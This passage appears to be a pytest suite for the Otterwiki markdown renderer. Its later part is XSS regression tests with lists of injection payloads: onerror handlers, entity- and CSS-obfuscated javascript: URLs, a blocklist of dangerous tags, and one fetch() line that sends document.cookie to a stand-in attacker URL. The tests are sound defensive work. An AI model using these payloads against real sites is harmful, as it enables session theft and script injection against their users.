    md = """>! Spoiler blocks reveal their
>! content on click on the icon."""
    html, _, _ = render.markdown(md)
    # easier testing
    html = html.replace("\n", "")
    assert (
        '<p>Spoiler blocks reveal their content on click on the icon.</p>'
        in html
    )
    assert 'spoiler-button' in html


def test_spoiler_after_list():
    md = """1. Test
2. Test

>! Spoiler content
"""
    html, _, _ = render.markdown(md)
    assert 'spoiler' in html, "spoiler not rendered after list"
    assert 'Spoiler content' in html


def test_spoiler_after_list_with_paragraph():
    md = """1. Test
2. Test

Another line

>! Spoiler content
"""
    html, _, _ = render.markdown(md)
    assert 'spoiler' in html, "spoiler not rendered after list with paragraph"
    assert 'Spoiler content' in html
    assert 'Another line' in html


def test_fold():
    md = """>| # Headline is used as summary
>| with the details folded."""
    html, _, _ = render.markdown(md)
    # easier testing
    html = html.replace("\n", "")
    # check headline
    assert '>Headline is used as summary</summary>' in html
    # check fold
    assert "<p>with the details folded.</p>" in html


def test_fold_after_list():
    md = """1. Test
2. Test

>| # Summary
>| Folded content
"""
    html, _, _ = render.markdown(md)
    assert 'collapse-panel' in html, "fold not rendered after list"
    assert 'Summary' in html
    assert 'Folded content' in html


def test_fold_after_list_with_paragraph():
    md = """1. Test
2. Test

Another line

>| # Summary
>| Folded content
"""
    html, _, _ = render.markdown(md)
    assert (
        'collapse-panel' in html
    ), "fold not rendered after list with paragraph"
    assert 'Summary' in html
    assert 'Folded content' in html
    assert 'Another line' in html


def test_all_alert_types():
    from otterwiki.renderer_plugins import mistunePluginAlerts

    def alert_tests():
        for type, icon in mistunePluginAlerts.TYPE_ICONS.items():
            yield type, icon
            yield type.lower(), icon

    for type, icon in alert_tests():
        md = f"> [!{type}]\n>text\n>text\n"
        html, _, _ = render.markdown(md)
        assert 'text\ntext' in html
        assert icon in html
        assert f"[!{type}]" not in html


def test_alerts():
    md = """random paragraph 1.

>[!TIP]
>Note content

random paragraph 2."""
    html, _, _ = render.markdown(md)
    # easier testing
    html = html.replace("\n", "")
    # check content
    assert 'Note content' in html
    assert 'Tip</div>'
    # make sure nothing is lost
    assert '<p>random paragraph 1.</p>' in html
    assert '<p>random paragraph 2.</p>' in html


def test_alert_after_list():
    md = """1. Test
2. Test

> [!TIP]
> Content
"""
    html, _, _ = render.markdown(md)
    assert 'quote-alert' in html, "alert not rendered after list"
    assert 'Content' in html


def test_alert_after_list_with_paragraph():
    md = """1. Test
2. Test

Another line

> [!TIP]
> Content
"""
    html, _, _ = render.markdown(md)
    assert (
        'quote-alert' in html
    ), "alert not rendered after list with paragraph"
    assert 'Content' in html
    assert 'Another line' in html


def test_mistunePluginAlerts():
    from otterwiki.renderer_plugins import mistunePluginAlerts

    for type, icon in mistunePluginAlerts.TYPE_ICONS.items():
        # check regexp
        md = f">[!{type}]\n>Note content\n>content\n"
        m = mistunePluginAlerts.ALERT_BLOCK.search(md)
        assert m is not None
        assert m.group(1) == type


def test_mermaid():
    md = """
```mermaid
graph TD;
    A-->B;
```
"""
    html, _, _ = render.markdown(md)
    assert """<pre class="mermaid">graph TD;
    A--&gt;B;\n</pre>""" in html


def test_pygments_render_python_doublebracket():
    code = """df[['a', "b"]]"""
    html = pygments_render(code, "python", linenumbers=False)
    code = BeautifulSoup(html, "html.parser").find(
        'div', {'class': 'highlight'}
    )
    assert code
    code = str(code.text)
    assert """df[['a', "b"]]""" in code


def test_render_python_doublebracket():
    # https://github.com/redimp/otterwiki/issues/190
    md = """```python
df[['a', "b"]]
```"""
    html, _, _ = render.markdown(md)
    code = BeautifulSoup(html, "html.parser").find(
        'div', {'class': 'highlight'}
    )
    assert code
    code = code.text
    assert """df[['a', "b"]]""" in code


def test_indent_preformatted_issue206():
    md = """# Preformatted

     Hello :) This is at 5 spaces.
     5 spaces here as well."""
    html, _, _ = render.markdown(md)
    pre = BeautifulSoup(html, "html.parser").find('pre')
    assert pre
    assert """ Hello :) This is at 5 spaces.
 5 spaces here as well.""" == pre.text
    # backtick block
    md = """# Code block

```
 One leading space here
  and two here.
```
"""
    html, _, _ = render.markdown(md)
    pre = BeautifulSoup(html, "html.parser").find('pre')
    assert pre
    assert """ One leading space here
  and two here.\n""" == pre.text

    # backtick block with language
    md = """# Code block

```c
 int main(int argc, char **argv) {
  }
```
"""
    html, _, _ = render.markdown(md)
    code = BeautifulSoup(html, "html.parser").find(
        'div', {'class': 'highlight'}
    )
    assert code
    assert """ int main(int argc, char **argv) {
  }\n""" == code.text


def test_indent_preformatted_issue212():
    md = """# Example page

    This is preformatted.

This is regular."""
    html, _, _ = render.markdown(md)
    pre = BeautifulSoup(html, "html.parser").find('pre')
    assert pre
    assert """This is preformatted.\n""" == pre.text


def test_indent_preformatted_blank_lines_issue566():
    # blank lines inside an indented code block must not truncate it,
    # regardless of whether the blank line is empty or contains 4 spaces.
    for blank in ("", "    "):
        md = (
            "# t\n\nSome text.\n\n"
            "    some_code()\n" + blank + "\n    some_more_code()\n\n"
            "Some more text."
        )
        html, _, _ = render.markdown(md)
        pre = BeautifulSoup(html, "html.parser").find('pre')
        assert pre
        assert "some_code()\n\nsome_more_code()\n" == pre.text


def test_nested_list():
    md = """# Nested lists
1. A
    - B
    - C
2. D
"""
    html, _, _ = render.markdown(md)
    ol = BeautifulSoup(html, "html.parser").find('ol')
    assert ol
    li = ol.find_all("li")  # pyright: ignore
    assert len(li) == 4
    ul = li[0].find("ul")
    assert ul
    li = ul.find_all("li")  # pyright: ignore
    assert len(li) == 2


def test_empty_blocks_issue216():
    md = """:::info
:::
    """
    html, _, _ = render.markdown(md)
    assert html

    md = """>|"""
    html, _, _ = render.markdown(md)
    assert html


def test_frontmatter():
    md = """---
title: Title from frontmatter
tag: test
date: 2025-04-06 11:05:01
---
    """
    html, _, _ = render.markdown(md)
    soup = BeautifulSoup(html, "html.parser")
    assert soup
    # check if the "title" key added a <h1></h1>
    h1 = soup.find("h1")
    assert h1
    assert h1.text == "Title from frontmatter"
    # check if the tag was added to the frontmatter
    details = soup.find("details", {"id": "frontmatter"})
    assert details
    pre = details.find("pre")
    assert pre is not None
    assert hasattr(pre, "text")
    assert "tag: test" in pre.text  # pyright:ignore


def test_frontmatter_does_not_add_empty_paragraph():
    md = """---
title: Title from frontmatter
---
# Heading
"""
    html, _, _ = render.markdown(md)
    assert "<p></p>" not in html
    assert re.search(r'</details>\s*<h1 id="heading">', html)


def test_frontmatter_only_does_not_add_empty_paragraph():
    for md in [
        "---\ntitle: Title from frontmatter\n---",
        "---\ntitle: Title from frontmatter\n---\n",
        "---\ntitle: Title from frontmatter\n---  \n",
    ]:
        html, _, _ = render.markdown(md)
        assert (
            '<details class="collapse-panel" dir="ltr" id="frontmatter">'
            in html
        )
        assert '<h1 id="title-from-frontmatter">' in html
        assert "<p></p>" not in html


FRONTMATTER_TITLE = "---\ntitle: Title from frontmatter\n---\n"
FRONTMATTER_H1 = '<h1 id="title-from-frontmatter">'


@pytest.mark.parametrize(
    "md",
    [
        # a # in code or in a comment is not a heading
        "```bash\n# install\n```\n",
        "~~~\n# install\n~~~\n",
        "```\n# not closed\n",
        "Text\n\n    # install\n",
        "- item\n\n  ```\n  # install\n  ```\n",
        "<!--\n# comment\n-->\n",
        # the header of a ::: block is rendered as an h4
        "::: info\n# Header\nBody\n:::\n",
    ],
)
def test_frontmatter_title_ignores_hash_in_code(md):
    html, _, _ = render.markdown(FRONTMATTER_TITLE + md)
    assert FRONTMATTER_H1 in html
    assert html.count("<h1") == 1


@pytest.mark.parametrize(
    "md",
    [
        "# Heading\n\n```\n# install\n```\n",
        "```\n# install\n```\n\n# Heading\n",
        "Heading\n=======\n",
        "- # Heading\n",
        "> # Heading\n",
    ],
)
def test_frontmatter_title_replaced_by_h1(md):
    html, _, _ = render.markdown(FRONTMATTER_TITLE + md)
    assert FRONTMATTER_H1 not in html
    assert '<h1 id="heading">' in html
    assert html.count("<h1") == 1


@pytest.mark.parametrize("md", ["#\n", "<h1>Raw</h1>\n"])
def test_frontmatter_title_not_replaced(md):
    # an empty heading and a raw <h1> tag do not replace the title
    html, _, _ = render.markdown(FRONTMATTER_TITLE + md)
    assert FRONTMATTER_H1 in html


def test_frontmatter_title_check_no_backtracking():
    # the check for an existing H1 must not take quadratic time on many
    # lines of whitespace
    md = FRONTMATTER_TITLE + "Text\n" + " \n" * 80000
    t_start = time.perf_counter()
    render.markdown(md)
    assert time.perf_counter() - t_start < 1


def test_frontmatter_title_is_a_heading():
    md = "---\ntitle: My Title\n---\n## Intro\n\n## My Title\n"
    html, toc, _ = render.markdown(md)
    # the title has an anchor like every other heading
    h1 = BeautifulSoup(html, "html.parser").find("h1")
    assert h1 is not None
    assert h1.get("id") == "my-title-1"
    assert h1.get_text() == "My Title"
    anchor = h1.find("a", class_="anchor")
    assert anchor is not None
    assert anchor.get("href") == "#my-title-1"
    # the title comes first in the toc, the anchors of the headings in the
    # markdown do not change
    assert toc == [
        (0, "My Title", 1, "My Title", "my-title-1"),
        (1, "Intro", 2, "Intro", "intro"),
        (2, "My Title", 2, "My Title", "my-title"),
    ]
    # an H1 in the markdown replaces the title, also in the toc
    _, toc, _ = render.markdown("---\ntitle: My Title\n---\n# Heading\n")
    assert [t[3] for t in toc] == ["Heading"]


def test_frontmatter_closing_delimiter_must_be_three_dashes():
    md = """---
title: Not frontmatter
----
# Heading
"""
    html, _, _ = render.markdown(md)
    assert 'id="frontmatter"' not in html
    assert "<p>-</p>" not in html
    assert '<h1 id="heading">' in html


def test_library_requirements_mermaid():
    md = """
```mermaid
graph TD;
    A-->B;
```
"""
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mermaid'] is True
    assert library_requirements['requires_mathjax'] is False
    assert '<pre class="mermaid">' in html


def test_library_requirements_mathjax_inline():
    md = "This is inline math: `$a^2+b^2=c^2$`"
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mermaid'] is False
    assert library_requirements['requires_mathjax'] is True
    assert "\\(a^2+b^2=c^2\\)" in html


def test_library_requirements_mathjax_inline_dollar():
    md = "Some text $a=b$ more text."
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mathjax'] is True
    assert "\\(a=b\\)" in html


def test_library_requirements_mathjax_display_inline():
    md = "Inline display: $$x+y=z$$ end."
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mathjax'] is True
    assert "\\[x+y=z\\]" in html


def test_library_requirements_mathjax_display_block():
    md = """Some intro text.

$$
a^2 + b^2 = c^2
$$

End text."""
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mathjax'] is True
    assert "\\[" in html and "\\]" in html


def test_library_requirements_mathjax_block():
    md = """# Math Example

Here is a math block:

```math
x + y = z
```

End of example."""
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mermaid'] is False
    assert library_requirements['requires_mathjax'] is True
    assert "\\[x + y = z\\]" in html
    assert "<h1" in html


def test_library_requirements_both():
    md = """
# Test Page

Inline math: `$E=mc^2$`

```mermaid
graph TD;
    A-->B;
```

Math block:
```math
F = ma
```
"""
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mermaid'] is True
    assert library_requirements['requires_mathjax'] is True
    assert "\\(E=mc^2\\)" in html
    assert '<pre class="mermaid">' in html
    assert "\\[F = ma\\]" in html


def test_library_requirements_none():
    md = """
# Simple Page

Just some **bold** and *italic* text.

- List item 1
- List item 2

| Column 1 | Column 2 |
|----------|----------|
| Cell 1   | Cell 2   |
"""
    html, toc, library_requirements = render.markdown(md)
    assert library_requirements['requires_mermaid'] is False
    assert library_requirements['requires_mathjax'] is False
    assert "<strong>bold</strong>" in html
    assert "<em>italic</em>" in html


def test_img_escape():
    text = "![\"onerror=\"alert(document.cookie)](http://example.com/notexisting.png)"
    html, _, _ = render.markdown(text)
    img_html = BeautifulSoup(html, "html.parser").find('img')
    assert img_html
    assert "onerror" not in img_html.attrs

    md = "![\"onerror=\"fetch('https://example.com/?attacker='+document.cookie)](http://example.com/x.png)"
    html, _, _ = render.markdown(md)
    img_html = BeautifulSoup(html, "html.parser").find('img')
    assert img_html
    assert img_html.attrs.get("onerror", None) == None

    text = "![](javascript:alert(document.cookie))"
    html, _, _ = render.markdown(text)
    img_html = BeautifulSoup(html, "html.parser").find('img')
    assert img_html
    assert img_html.attrs.get("src", None) == "#harmful-link"


def test_link():
    md = "[Some Text](http://example.com)"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href", None) == "http://example.com"
    assert a_html.text == "Some Text"

    md = "[](http://example.com)"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href", None) == "http://example.com"
    assert a_html.text == "http://example.com"

    md = "[Some Text](http://example.com \"With a title\")"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href", None) == "http://example.com"
    assert a_html.attrs.get("title", None) == "With a title"

    md = "[](http://example.com \"With a title\")"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href", None) == "http://example.com"
    assert a_html.text == "http://example.com"
    assert a_html.attrs.get("title", None) == "With a title"


def test_link_url_with_entity_issue545():
    """https://github.com/redimp/otterwiki/issues/545

    The exact markdown from the issue. With explicit link text the URL
    only appears in the href, where the ampersand is escaped as `&amp;`
    so the browser decodes it back to the literal URL. The `®` entity
    must not appear.
    """
    md = "[this is a linkt](https://example.com/file&reg=something)"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert (
        a_html.attrs.get("href", None)
        == "https://example.com/file&reg=something"
    )
    assert a_html.text == "this is a linkt"
    assert "®" not in html
    assert 'href="https://example.com/file&amp;reg=something"' in html


def test_link_url_trailing_entity_issue545():
    """https://github.com/redimp/otterwiki/issues/545

    An entity-like sequence at the very end of the URL (a trailing `&reg`
    with no `=` behind it) is the case that actually leaked: escape_url
    strips the escaping safe_url adds, and the final BeautifulSoup pass
    then decodes the bare `&reg` into ®. The ampersand has to survive as
    `&amp;` in the href so the browser gets the literal URL back.
    """
    md = "[text](https://example.com/?x=1&reg)"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href", None) == "https://example.com/?x=1&reg"
    assert a_html.text == "text"
    assert "®" not in html
    assert 'href="https://example.com/?x=1&amp;reg"' in html


def test_link_empty_text_url_with_entity_issue545():
    """https://github.com/redimp/otterwiki/issues/545

    When a link has empty text the URL is used as the display text.
    A URL containing an ampersand sequence that looks like an HTML
    entity (e.g. `&reg`) must not be rendered as that entity (®);
    the ampersand has to be escaped in the visible text just like it
    is in the href.
    """
    md = "[](https://example.com/file&reg=something)"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    # href is preserved
    assert (
        a_html.attrs.get("href", None)
        == "https://example.com/file&reg=something"
    )
    # visible text must be the literal url, not contain the ® entity
    assert a_html.text == "https://example.com/file&reg=something"
    assert "®" not in html
    # the raw html must escape the ampersand in the link body
    assert "&amp;reg=something</a>" in html


def test_link_ref_definition_double_quoted_title():
    """CommonMark 4.7: [label]: URL "title" — definition is silent, ref renders as link."""
    md = '[example]: http://example.com "Example title"\n\n[example]\n'
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href") == "http://example.com"
    assert a_html.attrs.get("title") == "Example title"
    assert a_html.text == "example"


def test_link_ref_definition_single_quoted_title():
    """CommonMark 4.7: [label]: URL 'title' — definition is silent, ref renders as link."""
    md = "[example]: http://example.com 'Example title'\n\n[example]\n"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href") == "http://example.com"
    assert a_html.attrs.get("title") == "Example title"
    assert a_html.text == "example"


def test_link_ref_definition_paren_title():
    """CommonMark 4.7: [label]: URL (title) — definition is silent, ref renders as link."""
    md = "[example]: http://example.com (Example title)\n\n[example]\n"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href") == "http://example.com"
    assert a_html.attrs.get("title") == "Example title"
    assert a_html.text == "example"


def test_link_ref_definition_no_title():
    """CommonMark 4.7: [label]: URL — definition without title is silent, ref renders as link."""
    md = "[example]: http://example.com\n\n[example]\n"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href") == "http://example.com"
    assert a_html.attrs.get("title") is None
    assert a_html.text == "example"


def test_link_ref_definition_produces_no_output():
    """CommonMark 4.7: a bare link reference definition must produce no output."""
    for defn in [
        "[x]: http://example.com\n",
        '[x]: http://example.com "double"\n',
        "[x]: http://example.com 'single'\n",
        "[x]: http://example.com (paren)\n",
    ]:
        html, _, _ = render.markdown(defn)
        assert (
            BeautifulSoup(html, "html.parser").get_text().strip() == ""
        ), f"definition produced output: {html!r}"


def test_modeline_not_rendered():
    """Link reference definitions with paren-delimited titles (e.g. vim modelines)
    must be consumed silently and not appear in the rendered output."""
    md = "[modeline]: # ( vim: set fenc=utf-8 spell tw=78 ft=markdown spl=en: )\n"
    html, _, _ = render.markdown(md)
    assert "modeline" not in html
    assert "vim:" not in html


def test_link_escape():
    md = "[click me](javascript:alert(document.cookie))"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href", None) == "#harmful-link"

    md = "[`fixed width code`](http://example.com)"
    html, _, _ = render.markdown(md)
    a_html = BeautifulSoup(html, "html.parser").find('a')
    assert a_html
    assert a_html.attrs.get("href", None) == "http://example.com"
    assert a_html.text == "fixed width code"
    code_html = a_html.findChild("code")
    assert str(code_html) == "<code>fixed width code</code>"


def _assert_no_event_handlers(html):
    """Fail if any rendered tag carries an on* event-handler attribute."""
    soup = BeautifulSoup(html, "html.parser")
    for tag in soup.find_all(True):
        for attr in tag.attrs:
            assert not attr.lower().startswith(
                "on"
            ), f"event handler {attr!r} injected on <{tag.name}>: {html!r}"


def test_fancyblock_family_no_xss():
    """A crafted ::: family must not break out of the class attribute."""
    md = '::: x" onmouseover="alert(1)\nbody\n:::\n'
    html, _, _ = render.markdown(md)
    _assert_no_event_handlers(html)
    # the crafted quote is escaped, so the class attribute stays a single
    # inert value and no onmouseover attribute node is created
    soup = BeautifulSoup(html, "html.parser")
    div = soup.find("div", class_="alert")
    assert div is not None
    assert "onmouseover" not in div.attrs
    # legitimate custom family still yields its class
    html, _, _ = render.markdown("::: info\nbody\n:::\n")
    assert "alert-primary" in html


def test_fancyblock_header_no_xss():
    """A crafted ::: header line must not inject HTML."""
    md = "::: info\n# <img src=x onerror=alert(1)>\nbody\n:::\n"
    html, _, _ = render.markdown(md)
    _assert_no_event_handlers(html)
    assert "<img" not in html
    # legitimate header still renders as an alert-heading
    html, _, _ = render.markdown("::: info\n# Heading\nbody\n:::\n")
    soup = BeautifulSoup(html, "html.parser")
    heading = soup.find("h4", class_="alert-heading")
    assert heading is not None
    assert heading.get_text(strip=True) == "Heading"


def test_fold_header_no_xss():
    """A crafted fold header must not inject HTML."""
    md = ">| # <img src=x onerror=alert(1)>\n>| body\n"
    html, _, _ = render.markdown(md)
    _assert_no_event_handlers(html)
    assert "<img" not in html
    # a normal fold still renders a summary
    html, _, _ = render.markdown(">| body\n")
    soup = BeautifulSoup(html, "html.parser")
    assert soup.find("summary", class_="collapse-header") is not None


def test_math_no_xss():
    """Crafted math source must not inject HTML into the MathJax text node."""
    # The block-math payloads are wrapped in surrounding paragraphs so the
    # rendered output contains real HTML tags. A standalone math block renders
    # to a tag-less "\\[...\\]" string, whose backslash delimiters otherwise
    # trip BeautifulSoup's MarkupResemblesLocatorWarning (it mistakes them for
    # a file path). The wrapping does not affect what is being tested.
    payloads = [
        "Text before\n\n$$<img src=x onerror=alert(1)>$$\n\nText after",
        "inline $<img src=x onerror=alert(1)>$ text",
        "- $$<img src=x onerror=alert(1)>$$\n",
    ]
    for md in payloads:
        html, _, _ = render.markdown(md)
        _assert_no_event_handlers(html)
        assert "<img" not in html
    # legitimate math still typesets (angle brackets/ampersands survive as
    # entities that the browser decodes back before MathJax reads them)
    html, _, _ = render.markdown("inline $a < b$ text")
    assert "\\(a &lt; b\\)" in html
    html, _, _ = render.markdown("Text before\n\n$$a & b$$\n\nText after")
    assert "\\[a &amp; b\\]" in html


def test_frontmatter_title_no_xss():
    """A crafted frontmatter title must not inject HTML into the <h1>."""
    md = "---\ntitle: <img src=x onerror=alert(1)>\n---\n"
    html, _, _ = render.markdown(md)
    _assert_no_event_handlers(html)
    assert "<img" not in html
    # a normal title still yields an <h1>
    html, _, _ = render.markdown("---\ntitle: My Title\n---\n")
    soup = BeautifulSoup(html, "html.parser")
    h1 = soup.find("h1")
    assert h1 is not None
    assert h1.get_text(strip=True) == "My Title"


def test_frontmatter_body_no_xss():
    """A crafted frontmatter body must not break out of the <pre> block."""
    md = '---\nfoo: "</pre><img src=x onerror=alert(2)>"\n---\n'
    html, _, _ = render.markdown(md)
    _assert_no_event_handlers(html)
    assert "<img" not in html


#
# html entities are rendered as characters (escape=False), these tests make
# sure that this does not open a way to inject script or to obfuscate a
# dangerous protocol
#

_ENTITY_XSS_PAYLOADS = [
    # entity encoded tags must stay text
    "&lt;script&gt;alert(1)&lt;/script&gt;",
    "&#60;script&#62;alert(1)&#60;/script&#62;",
    "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
    "&#60;&#115;&#99;&#114;&#105;&#112;&#116;&#62;alert(1)",
    "&#X3C;SCRIPT&#X3E;alert(1)&#X3C;/SCRIPT&#X3E;",
    "&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;",
    "&lt;img src=x onerror=alert(1)&gt;",
    "&#60;img src=x onerror=alert(1)&#62;",
    "&NewLine;&lt;script&gt;alert(1)&lt;/script&gt;",
    "&#0;&lt;script&gt;alert(1)&lt;/script&gt;",
    "&#xD800;&lt;img src=x onerror=alert(1)&gt;",
    "&#x110000;&lt;img src=x onerror=alert(1)&gt;",
    # entities must not break out of attributes of allowed raw html
    '<span title="a&quot; onmouseover=&quot;alert(1)">x</span>',
    "<span title='a&#39; onmouseover=&#39;alert(1)'>x</span>",
    '<span class="a&quot;onclick=&quot;alert(1)">x</span>',
    '<span title="a&gt;&lt;script&gt;alert(1)&lt;/script&gt;">x</span>',
    '<span title="a">&#34; onmouseover=&#34;alert(1)</span>',
    '<span class="a">&#39; onmouseover=&#39;alert(1)</span>',
    '<span title="a&#10;onclick=alert(1)">x</span>',
    "<span>&#x0;<img src=x onerror=alert(1)></span>",
    "<div>\n\n&#60;img src=x onerror=alert(1)&#62;\n\n</div>",
    # entity obfuscated protocols
    "[click](&#106;avascript:alert(1))",
    "[click](java&#115;cript:alert(1))",
    "[click](jav&#x09;ascript:alert(1))",
    "[click](javascript&colon;alert(1))",
    "[click](&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3a;alert(1))",
    "![alt](&#106;avascript:alert(1))",
    "<java&#115;cript:alert(1)>",
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="&amp;#106;avascript:alert(1)">x</a>',
    '<a href="&#10;javascript:alert(1)">x</a>',
    '<img src="jav&#x0A;ascript:alert(1)">',
    '<video poster="jav&#9;ascript:alert(1)" controls></video>',
    "[[java&#115;cript:alert(1)|x]]",
    # entities in inline text that ends up in an attribute
    '[a&quot; onmouseover=&quot;alert(1)](http://example.com)',
    "[a&#39; onmouseover=&#39;alert(1)](http://example.com)",
    '![a&quot; onerror=&quot;alert(1)](http://example.com/y.png)',
    "![a&#39; onerror=&#39;alert(1)](http://example.com/y.png)",
    '![a](http://example.com/y.png "t&quot; onerror=&quot;alert(1)")',
    "# a&quot; onclick=&quot;alert(1)",
    "# a&#39; onclick=&#39;alert(1)",
    "# &lt;script&gt;alert(1)&lt;/script&gt;",
    "*[HTML]: a&quot; onclick=&quot;alert(1)\n\nHTML",
    "[[page|a&quot; onclick=&quot;alert(1)]]",
    "[[&lt;script&gt;alert(1)&lt;/script&gt;]]",
    # entities inside the otterwiki block plugins
    "==&lt;script&gt;alert(1)&lt;/script&gt;==",
    ">! &lt;script&gt;alert(1)&lt;/script&gt;",
    ">| header a&quot; onclick=&quot;alert(1)\n>| body",
    "> [!NOTE]\n> &lt;script&gt;alert(1)&lt;/script&gt;",
    "::: info a&quot; onclick=&quot;x\ncontent\n:::",
    "| a |\n|---|\n| &lt;script&gt;alert(1)&lt;/script&gt; |",
    "- [ ] &lt;script&gt;alert(1)&lt;/script&gt;",
    "text[^1]\n\n[^1]: &lt;script&gt;alert(1)&lt;/script&gt;",
    "---\ntitle: a&quot; onclick=&quot;alert(1)\n---\n\ntext",
    "```\n&lt;script&gt;alert(1)&lt;/script&gt;\n```",
    "```html\n&lt;script&gt;alert(1)&lt;/script&gt;\n```",
    "    &lt;script&gt;alert(1)&lt;/script&gt;",
    "```mermaid\n&lt;script&gt;alert(1)&lt;/script&gt;\n```",
    "`&lt;script&gt;alert(1)&lt;/script&gt;`",
]

# the event handlers otterwiki renders itself, see renderer.py and
# renderer_plugins.py
_OTTERWIKI_EVENT_HANDLERS = {
    "otterwiki.copy_to_clipboard(this);",
    "otterwiki.toggle_spoiler(this)",
}

_INJECTED_TAGS = {
    "script",
    "iframe",
    "object",
    "embed",
    "base",
    "form",
    "svg",
    "math",
    "frame",
    "frameset",
    "applet",
}

_INJECTED_PROTOCOLS = ("javascript:", "vbscript:", "data:text/html")


def _find_injections(html):
    """Return the script injection vectors found in html, if any."""
    problems = []
    soup = BeautifulSoup(html, "html.parser")
    for tag in soup.find_all(True):
        name = tag.name.lower()
        if name in _INJECTED_TAGS:
            problems.append(f"tag <{name}>")
        for attr, value in (tag.attrs or {}).items():
            if isinstance(value, list):
                value = " ".join(value)
            if (
                attr.lower().startswith("on")
                and value not in _OTTERWIKI_EVENT_HANDLERS
            ):
                problems.append(f"event handler {attr} on <{name}>")
            if not isinstance(value, str):
                continue
            # normalize like a browser does before resolving the protocol
            normalized = re.sub(
                r"[\x00-\x20\x7f]", "", html_module.unescape(value)
            ).lower()
            if normalized.startswith(_INJECTED_PROTOCOLS):
                problems.append(f"dangerous protocol in {attr} on <{name}>")
            if attr.lower() == "style" and is_dangerous_style(value):
                problems.append(f"dangerous css in style on <{name}>")
    return sorted(set(problems))


def test_entities_no_xss():
    for md in _ENTITY_XSS_PAYLOADS:
        html, _, _ = render.markdown(md)
        assert not _find_injections(html), (md, html)
        # the same in preview mode, where the cursor span is injected
        html, _, _ = render.markdown(md, cursor=0)
        assert not _find_injections(html), (md, html)


def test_entities_no_xss_with_custom_allowlist():
    renderer = OtterwikiRenderer(
        config={"RENDERER_HTML_ALLOWLIST": "span[data-x], div[data-y]"}
    )
    for md in _ENTITY_XSS_PAYLOADS:
        html, _, _ = renderer.markdown(md)
        assert not _find_injections(html), (md, html)


def test_entities_are_rendered():
    """The entities themselves must arrive in the browser (issue: &middot;)."""
    for md, expected in [
        ("a &middot; b", "·"),
        ("a &#183; b", "·"),
        ("a &#xB7; b", "·"),
        ("&copy; 2026", "©"),
        ("5 &lt; 6", "5 &lt; 6"),
        ("AT&amp;T", "AT&amp;T"),
    ]:
        html, _, _ = render.markdown(md)
        assert expected in html, (md, html)


def test_entity_encoded_heading_escaped_in_page(test_client):
    """A heading with entity encoded html ends up in the page title, the
    og:title meta tag and the toc: all of them must escape it."""
    payloads = [
        "# &lt;script&gt;alert(1)&lt;/script&gt;\n\ntext\n",
        "# &lt;img src=x onerror=alert(1)&gt;\n\ntext\n",
        '# a&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;\n\ntext\n',
    ]
    for i, content in enumerate(payloads):
        rv = test_client.post(
            f"/EntityHeading{i}/save",
            data={"content": content, "commit": "test"},
            follow_redirects=True,
        )
        assert rv.status_code == 200
        html = rv.data.decode()
        # nothing is unescaped anywhere in the response
        assert "<script>alert(1)" not in html
        assert "<img src=x" not in html
        # and the rendered page carries no injected tag or handler
        article = BeautifulSoup(html, "html.parser").find("article")
        assert article is not None
        assert not _find_injections(str(article)), html


def test_clean_html_style_dangerous():
    """A style attribute must not smuggle script or a remote stylesheet."""
    vectors = [
        # url() with a dangerous protocol
        '<span style="background:url(javascript:alert(1))">x</span>',
        '<span style="background:url(\'javascript:alert(1)\')">x</span>',
        '<span style="background:url(&quot;javascript:alert(1)&quot;)">x</span>',
        '<span style="background: url( javascript:alert(1) )">x</span>',
        '<span style="background:URL(JavaScript:alert(1))">x</span>',
        '<span style="background:url(vbscript:alert(1))">x</span>',
        '<span style="background:url(data:text/html,<script>alert(1)</script>)">x</span>',
        # entity encoded
        '<span style="background:url(&#106;avascript:alert(1))">x</span>',
        '<span style="background:url(jav&#x09;ascript:alert(1))">x</span>',
        '<span style="&#98;ackground:url(&#106;avascript:alert(1))">x</span>',
        # css escapes
        r'<span style="background:url(\6a avascript:alert(1))">x</span>',
        r'<span style="background:url(\6A\61\76\61\73\63\72\69\70\74\3a alert(1))">x</span>',
        r'<span style="background:url(j\61vascript:alert(1))">x</span>',
        # css comments
        '<span style="background:url(/**/javascript:alert(1))">x</span>',
        '<span style="width:expr/**/ession(alert(1))">x</span>',
        # script constructs
        '<span style="width:expression(alert(1))">x</span>',
        '<span style="behavior:url(#default#time2)">x</span>',
        '<span style="-moz-binding:url(http://example.com/x.xml#e)">x</span>',
